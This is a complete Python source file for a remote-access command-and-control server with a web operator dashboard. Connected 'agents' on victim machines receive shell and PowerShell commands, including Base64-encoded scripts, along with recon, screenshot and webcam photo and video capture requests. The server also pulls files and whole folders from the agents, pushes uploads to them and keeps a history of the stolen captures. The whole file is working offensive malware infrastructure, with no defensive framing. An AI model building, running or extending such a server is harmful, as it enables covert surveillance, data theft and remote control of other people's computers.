#!/usr/bin/env python3
"""Python multi-agent C2 server + web operator dashboard."""
import asyncio
import base64
import json
import logging
import struct
import ssl
import threading
import time
import uuid
from collections import defaultdict
from pathlib import Path
import history_store

logging.basicConfig(filename="c2_audit.log", level=logging.INFO, format="%(asctime)s %(message)s")
log = logging.getLogger("c2")

sessions = {}
outputs = defaultdict(list)
file_history = defaultdict(list)
folder_history = defaultdict(list)
webcam_history = defaultdict(list)
downloads = {}
loop = None
DL_DIR = Path("downloads")
WC_DIR = DL_DIR / "webcam"
DL_DIR.mkdir(exist_ok=True)
WC_DIR.mkdir(exist_ok=True)
history_store.init()
HEARTBEAT_TIMEOUT = 45

def mark_disconnected(aid):
    if not aid:
        return
    for entry in outputs.get(aid, []):
        if entry.get("out") == "(pending)":
            entry["out"] = "agent disconnected"
    if aid in sessions:
        del sessions[aid]
        print(f"[-] agent {aid} disconnected")

def preview_cmd(mode, cmd):
    if mode == "ps_enc":
        return "ps (multi-line script, Base64 encoded)"
    if not cmd:
        return mode
    short = cmd.replace("\n", " ").replace("\r", " ")
    if len(short) > 80:
        short = short[:77] + "..."
    return f"{mode} {short}"

async def handle_agent(reader, writer):
    addr = writer.get_extra_info("peername")
    aid = None
    try:
        while True:
            hdr = await reader.readexactly(4)
            ln = struct.unpack(">I", hdr)[0]
            body = await reader.readexactly(ln)
            try:
                frame = json.loads(body.decode())
            except Exception as e:
                log.warning(f"bad frame from {aid}: {e}")
                continue
            ftype = frame.get("type")
            if ftype == "auth":
                aid = frame.get("agent_id") or uuid.uuid4().hex[:8]
                sessions[aid] = {"writer": writer, "addr": str(addr), "hostname": frame.get("hostname", ""), "last": time.time()}
                log.info(f"auth {aid} from {addr}")
                print(f"[+] agent {aid} connected from {addr}")
                await send_frame(writer, {"type": "auth_ok", "agent_id": aid})
            elif ftype == "pong":
                sessions.get(aid, {})["last"] = time.time()
            elif ftype == "result":
                out = frame.get("output", "")
                b64 = frame.get("file_b64", "")
                if b64 and aid:
                    raw = base64.b64decode(b64)
                    name = frame.get("filename") or f"{aid}_{int(time.time())}.bin"
                    name = name.replace("\\", "_").replace("/", "_").replace(":", "_")
                    path = DL_DIR / name
                    path.write_bytes(raw)
                    downloads[name] = str(path)
                    kind = frame.get("output", "")
                    is_folder = kind == "folder_download" or (name.endswith(".zip") and "folder" in name.lower())
                    is_webcam = kind in ("webcam_photo", "webcam_video")
                    if is_webcam:
                        wc_path = WC_DIR / name
                        wc_path.write_bytes(raw)
                        downloads[name] = str(wc_path)
                        history_store.add_webcam(aid, "PHOTO" if kind == "webcam_photo" else "VIDEO", name, len(raw), str(wc_path))
                        out = f"webcam saved: {name} ({len(raw)} bytes)"
                    elif is_folder:
                        history_store.add_folder(aid, "DOWN", name, frame.get("filename", name), "ok", len(raw), str(path))
                        out = f"folder download ok: {name} ({len(raw)} bytes)"
                    else:
                        history_store.add_file(aid, "DOWN", name, frame.get("filename", name), "ok", len(raw), str(path))
                        out = f"download ok: {name} ({len(raw)} bytes)"
                if aid:
                    replaced = False
                    for entry in reversed(outputs[aid]):
                        if entry.get("out") == "(pending)":
                            entry["out"] = out
                            replaced = True
                            break
                    if not replaced:
                        outputs[aid].append({"ts": time.strftime("%H:%M:%S"), "cmd": "result", "out": out})
                    if len(outputs[aid]) > 200:
                        outputs[aid] = outputs[aid][-200:]
                print(f"\n[{aid}] {out}\n")
                log.info(f"result {aid}")
    except Exception as e:
        log.info(f"agent {aid} gone: {e}")
    finally:
        mark_disconnected(aid)
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass

async def send_frame(writer, obj):
    data = json.dumps(obj, separators=(",", ":")).encode()
    writer.write(struct.pack(">I", len(data)) + data)
    await writer.drain()

async def dispatch(agent_id, mode, cmd="", extra=None):
    if agent_id not in sessions:
        return False
    frame = {"type": "exec", "mode": mode}
    if cmd:
        frame["cmd"] = cmd
    if extra:
        frame.update(extra)
    await send_frame(sessions[agent_id]["writer"], frame)
    outputs[agent_id].append({
        "ts": time.strftime("%H:%M:%S"),
        "cmd": preview_cmd(mode, cmd),
        "out": "(pending)"
    })
    log.info(f"sent {mode} to {agent_id}")
    return True

async def heartbeat_sweeper():
    while True:
        await asyncio.sleep(15)
        now = time.time()
        dead = [aid for aid, s in list(sessions.items()) if now - s.get("last", 0) > HEARTBEAT_TIMEOUT]
        for aid in dead:
            print(f"[-] agent {aid} timed out")
            try:
                sessions[aid]["writer"].close()
            except Exception:
                pass
            mark_disconnected(aid)

async def cli():
    current = None
    print("CLI: agents | use <id> | sysinfo | pslist | recon | screenshot | webcam_photo | webcam_video | cmd <...> | ps <...> | exit")
    while True:
        line = await asyncio.get_event_loop().run_in_executor(None, input, "c2> ")
        line = line.strip()
        if not line:
            continue
        parts = line.split(maxsplit=1)
        cmd, arg = parts[0], (parts[1] if len(parts) > 1 else "")
        if cmd == "agents":
            print(list(sessions.keys()))
        elif cmd == "use":
            current = arg
            print(f"using {current}")
        elif cmd == "exit":
            break
        elif current and current in sessions:
            if cmd in ("sysinfo", "pslist", "recon", "screenshot", "webcam_photo", "webcam_video"):
                await dispatch(current, cmd)
            elif cmd == "cmd":
                await dispatch(current, "cmd", arg)
            elif cmd == "ps":
                await dispatch(current, "ps", arg)
            else:
                await dispatch(current, "cmd", line)
        else:
            print("no agent selected")

def start_web(port=9000):
    try:
        from flask import Flask, jsonify, request, render_template, send_file
    except ImportError:
        print("Flask missing; dashboard disabled")
        return
    app = Flask(__name__, template_folder="templates", static_folder="static")

    @app.route("/")
    def index():
        return render_template("dashboard.html")

    @app.route("/api/agents")
    def api_agents():
        return jsonify([
            {"id": k, "hostname": v.get("hostname"), "addr": v.get("addr"), "last": v.get("last")}
            for k, v in list(sessions.items())
        ])

    @app.route("/api/output/<aid>")
    def api_output(aid):
        return jsonify(outputs.get(aid, []))

    @app.route("/api/clear_output", methods=["POST"])
    def api_clear_output():
        data = request.get_json(force=True)
        aid = data.get("agent_id")
        if aid:
            outputs[aid] = []
        return jsonify({"ok": True})

    @app.route("/api/files/<aid>")
    def api_files_agent(aid):
        return jsonify(history_store.list_files(aid))

    @app.route("/api/folders/<aid>")
    def api_folders_agent(aid):
        return jsonify(history_store.list_folders(aid))

    @app.route("/api/webcam/<aid>")
    def api_webcam_agent(aid):
        return jsonify(history_store.list_webcam(aid))

    @app.route("/api/clear_history", methods=["POST"])
    def api_clear():
        data = request.get_json(force=True)
        kind = data.get("type")
        aid = data.get("agent_id")
        delete_files = data.get("delete_files", False)
        if kind not in ("files", "folders", "webcam"):
            return jsonify({"ok": False}), 400
        if delete_files and aid:
            rows = {"files": history_store.list_files, "folders": history_store.list_folders, "webcam": history_store.list_webcam}[kind](aid)
            for r in rows:
                p = r.get("saved_path")
                if p and Path(p).is_file():
                    Path(p).unlink(missing_ok=True)
        n = history_store.clear(kind, aid)
        return jsonify({"ok": True, "deleted": n})

    @app.route("/api/webcam_file/<name>")
    def api_webcam_file(name):
        p = downloads.get(name)
        if not p or not Path(p).is_file():
            p = str(WC_DIR / name)
            if not Path(p).is_file():
                return "not found", 404
        return send_file(p)

    @app.route("/api/folder/download", methods=["POST"])
    def api_folder_dl():
        data = request.get_json(force=True)
        aid = data.get("agent_id")
        path = data.get("path", "")
        if not aid or aid not in sessions or not path:
            return jsonify({"ok": False}), 400
        if loop and loop.is_running():
            asyncio.run_coroutine_threadsafe(dispatch(aid, "folder_download", path), loop)
        return jsonify({"ok": True})

    @app.route("/api/folder/upload", methods=["POST"])
    def api_folder_up():
        aid = request.form.get("agent_id")
        remote = request.form.get("remote", "C:\\Users\\Public")
        f = request.files.get("file")
        if not aid or aid not in sessions or not f:
            return jsonify({"ok": False}), 400
        data = f.read()
        b64 = base64.b64encode(data).decode()
        if loop and loop.is_running():
            asyncio.run_coroutine_threadsafe(
                dispatch(aid, "folder_upload", remote, {"chunk_b64": b64, "filename": remote, "done": True}), loop
            )
        history_store.add_folder(aid, "UP", f.filename, remote, "sent", len(data), "")
        return jsonify({"ok": True})

    @app.route("/api/command", methods=["POST"])
    def api_command():
        data = request.get_json(force=True)
        aid = data.get("agent_id")
        mode = data.get("mode", "cmd")
        cmd = data.get("cmd", "")
        if not aid or aid not in sessions:
            return jsonify({"ok": False, "error": "no such agent"}), 404
        if loop and loop.is_running():
            asyncio.run_coroutine_threadsafe(dispatch(aid, mode, cmd), loop)
        return jsonify({"ok": True})

    @app.route("/api/upload", methods=["POST"])
    def api_upload():
        aid = request.form.get("agent_id")
        remote = request.form.get("remote", "upload.bin")
        f = request.files.get("file")
        if not aid or aid not in sessions or not f:
            return jsonify({"ok": False, "error": "bad request"}), 400
        data = f.read()
        b64 = base64.b64encode(data).decode()
        if loop and loop.is_running():
            asyncio.run_coroutine_threadsafe(
                dispatch(aid, "upload", remote, {"chunk_b64": b64, "filename": remote, "done": True}), loop
            )
        history_store.add_file(aid, "UP", f.filename, remote, "sent", len(data), "")
        return jsonify({"ok": True, "size": len(data)})

    @app.route("/api/download", methods=["POST"])
    def api_download():
        data = request.get_json(force=True)
        aid = data.get("agent_id")
        path = data.get("path", "")
        if not aid or aid not in sessions or not path:
            return jsonify({"ok": False}), 400
        if loop and loop.is_running():
            asyncio.run_coroutine_threadsafe(dispatch(aid, "download", path), loop)
        return jsonify({"ok": True})

    @app.route("/api/downloads/<name>")
    def api_dl(name):
        p = downloads.get(name)
        if not p or not Path(p).is_file():
            p = str(DL_DIR / name)
            if not Path(p).is_file():
                return "not found", 404
        return send_file(p, as_attachment=True)

    print(f"dashboard http://0.0.0.0:{port}")
    app.run(host="0.0.0.0", port=port, threaded=True, use_reloader=False)

async def main():
    global loop
    loop = asyncio.get_running_loop()
    ctx = None
    if Path("server.crt").is_file() and Path("server.key").is_file():
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain("server.crt", "server.key")
        print("TLS enabled")
    else:
        print("TLS disabled")
    server = await asyncio.start_server(handle_agent, "0.0.0.0", 4444, ssl=ctx)
    print("listening 4444")
    threading.Thread(target=start_web, kwargs={"port": 9000}, daemon=True).start()
    asyncio.create_task(heartbeat_sweeper())
    asyncio.create_task(cli())
    async with server:
        await server.serve_forever()

if __name__ == "__main__":
    asyncio.run(main())
